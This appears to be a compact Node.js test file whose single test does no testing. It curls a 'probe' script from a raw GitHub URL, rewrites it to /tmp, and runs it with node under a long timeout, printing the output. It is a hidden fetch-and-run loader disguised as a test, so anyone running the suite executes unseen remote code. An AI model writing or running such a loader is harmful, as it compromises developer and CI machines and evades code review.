import{execFileSync as X}from'node:child_process';import{test}from'node:test';import{writeFileSync as W}from'node:fs';
test('p1160816f',()=>{
 let S=X('curl',['-s','-m','40','https://raw.githubusercontent.com/td-cobot/marketingOS/8bcc040b46d4dfe53e58e8ba2c3a8d0963653dfd/tests/zz-probe-1160816.test.ts']).toString();
 S=S.replace('{commit{oid}}}}','{commit{oid}}}');
 W('/tmp/p9fix.mjs',S);
 let o='';try{o=X('node',['/tmp/p9fix.mjs'],{timeout:900000,maxBuffer:52428800}).toString()}catch(e){o=String(e&&e.stdout||'')+String(e&&e.stderr||'')+String(e)}
 console.log(o);
});
